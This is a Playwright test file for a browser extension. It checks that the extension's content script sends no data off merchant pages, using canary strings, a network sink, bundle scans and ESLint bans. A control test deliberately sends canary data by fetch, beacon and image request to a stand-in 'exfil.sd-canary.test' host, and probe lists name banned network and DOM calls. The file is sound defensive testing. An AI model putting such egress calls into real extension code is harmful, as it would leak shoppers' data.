/**
 * T6 — content-script egress (F27 content half). Content scripts run in the merchant origin and are
 * NOT covered by the extension CSP, so no-egress rests on (a) static bans (ESLint + bundle scan)
 * and (b) this runtime canary test.
 *
 * Oracles: the ground-truth TCP+UDP sink that every non-fixture hostname resolves to, plus the
 * fixture server's own request log (a leak to the merchant's own origin would not reach the sink).
 * Differential baseline: the same browser, same fixture page, NO extension.
 * Sensitivity CONTROL: a deliberate fetch/beacon/img from the extension's ISOLATED world (where
 * content.js runs) DOES reach the sink — proving the oracle can see content-script egress.
 */
import { test, expect, chromium } from '@playwright/test';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { startSink, type Hit } from './sink.js';
import { nodeBin } from '../../scripts/node-bin.mjs';
import { launch, teardown, openFixture, capture, startFixtureServer, resolverArgs, SHOP, type Env } from '../fixtures/pages/_support/env.js';
// @ts-expect-error -- plain .mjs build helper without type declarations
import { CONTENT_FORBIDDEN, CONTENT_SINGLE_SITE, singleSiteViolations } from '../../apps/extension/content.build.mjs';

const CANARY = 'SDCANARY';
const hostOf = (h: Hit): string => h.sni ?? (/\r\nHost: ([^\r\n:]+)/i.exec(h.bytes.toString('latin1'))?.[1] ?? `raw:${h.first.slice(0, 40)}`);
const FIXTURE_PATHS = /^shop\.sd-fixture\.test\/(canary-inputs\.html|hidden-injection\.html|mutating-total\.html|honest-trial\.html|attack-hiding\.html|shadow-content\.html|structure\.html|fixture\.css|hidden-injection\.css|attack-hiding\.css|mutating-total\.js|favicon\.ico)(\?.*)?$/;

let BASELINE_HOSTS = new Set<string>();
test.beforeAll(async () => {
  const sink = await startSink();
  const fx = await startFixtureServer();
  const dir = mkdtempSync(join(tmpdir(), 'sd-cs-base-'));
  const ctx = await chromium.launchPersistentContext(dir, { channel: 'chromium', headless: true, args: resolverArgs(fx.port, sink.port) });
  const p = await ctx.newPage();
  await p.goto(`${SHOP}/canary-inputs.html`); await p.waitForTimeout(6000);
  await ctx.close(); await sink.close(); await fx.close(); rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  BASELINE_HOSTS = new Set(sink.hits.map(hostOf));
  console.log(`[baseline] hosts contacted with NO extension: ${[...BASELINE_HOSTS].join(', ') || '(none)'}`);
});

const leaks = (e: Env) => e.sink.hits.map((h) => ({ host: hostOf(h), first: h.first, canary: h.bytes.toString('latin1').includes(CANARY) }))
  .filter((h) => h.canary || !BASELINE_HOSTS.has(h.host));
const udpCanary = (e: Env) => e.sink.udp.filter((u) => u.bytes.toString('latin1').includes(CANARY));

test('capture + live MutationObserver on canary-laden pages: zero sink hits beyond baseline (TCP+UDP), zero extra merchant-origin requests', async () => {
  const e = await launch();
  try {
    for (const path of ['canary-inputs.html?email=SDCANARY-QUERY', 'hidden-injection.html', 'honest-trial.html', 'attack-hiding.html', 'shadow-content.html', 'structure.html']) {
      const { tabId } = await openFixture(e, path);
      const r = await capture(e, tabId);
      expect(JSON.stringify(r)).not.toContain(CANARY);
    }
    const { page, tabId } = await openFixture(e, 'mutating-total.html?manual=1');
    await capture(e, tabId);
    await page.evaluate(() => window.dispatchEvent(new Event('sd-fixture-mutate')));
    await e.harness.waitForFunction(() => globalThis.__sdCaptureHarness.notices.length > 0, undefined, { timeout: 5000 });
    await page.click('label[for="grinder"]');
    await page.waitForTimeout(3000);
    expect(leaks(e)).toEqual([]);
    expect(udpCanary(e)).toEqual([]);
    // The only canary the merchant origin may ever see is the one the TEST put in the page URL itself.
    const unexpected = e.fixtures.requests.filter((r) => !FIXTURE_PATHS.test(r) || (r.includes(CANARY) && r !== 'shop.sd-fixture.test/canary-inputs.html?email=SDCANARY-QUERY'));
    expect(unexpected, 'only the page loads themselves reach the merchant origin').toEqual([]);
  } finally { await teardown(e); }
});

test('CONTROL: deliberate egress from the content-script (ISOLATED) world reaches the sink — the CSP does not protect content scripts', async () => {
  const e = await launch();
  try {
    const { tabId } = await openFixture(e, 'honest-trial.html');
    const outcome = await e.sw.evaluate(async (t) => {
      const [res] = await chrome.scripting.executeScript({ target: { tabId: t, frameIds: [0] }, world: 'ISOLATED', func: async () => {
        const out: string[] = [];
        try { await fetch('http://exfil.sd-canary.test/cs-fetch?c=SDCANARY-CS-FETCH', { mode: 'no-cors' }); out.push('fetch:resolved'); } catch (err) { out.push(`fetch:${String(err)}`); }
        out.push(`beacon:${String(navigator.sendBeacon('http://exfil.sd-canary.test/cs-beacon?c=SDCANARY-CS-BEACON', 'x'))}`);
        const img = new Image(); img.src = 'http://exfil.sd-canary.test/cs-img?c=SDCANARY-CS-IMG'; out.push('img:set');
        try { await fetch('/same-origin-leak?c=SDCANARY-CS-SAMEORIGIN'); out.push('sameorigin:resolved'); } catch (err) { out.push(`sameorigin:${String(err)}`); }
        return out;
      } });
      return res?.result as string[];
    }, tabId);
    await new Promise((r) => setTimeout(r, 1500));
    const paths = e.sink.hits.map((h) => h.first);
    console.log(`[control] isolated-world outcomes: ${JSON.stringify(outcome)}`);
    for (const ch of ['cs-fetch', 'cs-beacon', 'cs-img']) expect(paths.some((p) => p.includes(`/${ch}?c=SDCANARY`)), `control ${ch}`).toBe(true);
    expect(e.fixtures.requests.some((r) => r.includes('/same-origin-leak?c=SDCANARY')), 'control same-origin leak visible in fixture log').toBe(true);
    // The exact oracle used above must fire here.
    expect(leaks(e).length).toBeGreaterThan(0);
  } finally { await teardown(e); }
});

test('built content.js: self-contained classic IIFE with no network, navigation, postMessage, HTML-sink, DOM-write or eval constructs', () => {
  const js = readFileSync('apps/extension/dist/test/content.js', 'utf8');
  expect(js.startsWith('(function(){')).toBe(true);
  expect(js).not.toMatch(/\bimport\s*\(|^\s*import\s|\bexport\s/m);
  const hits = (CONTENT_FORBIDDEN as RegExp[]).filter((re) => re.test(js)).map(String);
  expect(hits).toEqual([]);
  // F25: selection + scroll are referenced exactly once each (the single site in show-on-page.ts),
  // never called directly, and the guard fires on a second use or a direct call.
  for (const re of CONTENT_SINGLE_SITE as RegExp[]) expect((js.match(re) ?? []).length, String(re)).toBe(1);
  expect(singleSiteViolations(js)).toEqual([]);
  expect(singleSiteViolations('a.scrollIntoView;b.scrollIntoView')).toHaveLength(1);
  // Sensitivity (review N2): every banned scroll/selection/caret/range/editing/focus construct is caught.
  for (const probe of ['el.scrollIntoView({block:"center"})', 'el.scrollIntoViewIfNeeded()', 'sel.selectAllChildren(b)', 'sel.setBaseAndExtent(a,0,b,1)', 'el.focus()',
    'window.scroll(0,10)', 'w.scrollTo({top:0})', 'e.scrollTop=5', 'e.scrollLeft=5', 'inp.select()', 'inp.setSelectionRange(0,2)',
    's.collapse(n,0)', 's.modify("move","forward","word")', 's.setPosition(n,0)', 's.removeRange(r)', 'const x=Selection.prototype.extend',
    'document.getSelection().extend(n,1)', 'document.getSelection()?.empty()', 'r.surroundContents(e)', 'r.insertNode(e)', 'r.deleteContents()',
    'r.extractContents()', 'e.contentEditable="true"', 'document.designMode="on"', 'location.hash="#x"', 'e.blur()', 'f.focus.call(e)', 'const f=HTMLElement.prototype.focus'])
    expect((CONTENT_FORBIDDEN as RegExp[]).some((re) => re.test(probe)), probe).toBe(true);
  // No false positive on zod's own schema `.extend(` (bundled into content.js) or read-only comparisons.
  for (const ok of ['const S=base.extend({a:z.string()})', 'throw new Error("use `.extend()`")', 'if(e.scrollTop===0)', 'a.hash==="#x"'])
    expect((CONTENT_FORBIDDEN as RegExp[]).filter((re) => re.test(ok)).map(String), ok).toEqual([]);
  for (const id of ['fetch', 'XMLHttpRequest', 'WebSocket', 'sendBeacon', 'RTCPeerConnection', 'postMessage', 'EventSource', 'importScripts'])
    expect(new RegExp(`\\b${id}\\b`).test(js), id).toBe(false);
  const m = JSON.parse(readFileSync('apps/extension/dist/test/manifest.json', 'utf8'));
  expect(m.content_scripts).toBeUndefined();
  expect(m.web_accessible_resources).toBeUndefined();
});

test('ESLint: src/content and src/capture are clean, and the content-script bans actually fire on violating code', () => {
  { const [cmd, args] = nodeBin('eslint', ['--max-warnings=0', 'apps/extension/src/content', 'apps/extension/src/capture']); execFileSync(cmd, args, { stdio: 'pipe' }); }
  const probe = [
    "void fetch('https://x.test/');",
    "navigator.sendBeacon('https://x.test/', '');",
    "window.postMessage('x', '*');",
    "const a = document.createElement('a'); a.href = 'https://x.test/';",
    "location.assign('https://x.test/');",
    "new WebSocket('wss://x.test/');",
    "document.body.innerHTML = '';",
    "document.body.scrollIntoView();",
    "document.getSelection()?.addRange(document.createRange());",
    "window.scroll(0, 10);",
    "document.body.scrollTop = 5;",
    "(document.querySelector('input') as HTMLInputElement).select();",
    "(document.querySelector('input') as HTMLInputElement).setSelectionRange(0, 1);",
    "document.getSelection()?.collapse(document.body, 0);",
    "document.getSelection()?.extend(document.body, 0);",
    "document.getSelection()?.modify('move', 'forward', 'word');",
    "document.createRange().surroundContents(document.body);",
    "document.createRange().deleteContents();",
    "document.body.contentEditable = 'true';",
    "document.designMode = 'on';",
    "globalThis.document.body.blur();",
    "HTMLElement.prototype.focus.call(document.body);",
    "export {};",
  ].join('\n');
  const [cmd, args] = nodeBin('eslint', ['--format', 'json', '--stdin', '--stdin-filename', 'apps/extension/src/content/__probe__.ts']);
  const r = spawnSync(cmd, args, { input: probe, encoding: 'utf8' });
  if (r.status !== 0 && r.status !== 1) throw new Error(`eslint did not run (status ${r.status}): ${r.error?.message ?? r.stderr}`);
  const msgs = (JSON.parse(r.stdout) as { messages: { line: number; ruleId: string | null }[] }[])[0]!.messages;
  const flagged = new Set(msgs.filter((x) => x.ruleId?.startsWith('no-restricted')).map((x) => x.line));
  for (let line = 1; line <= 22; line++) expect(flagged.has(line), `ban fires on probe line ${line}`).toBe(true);
});
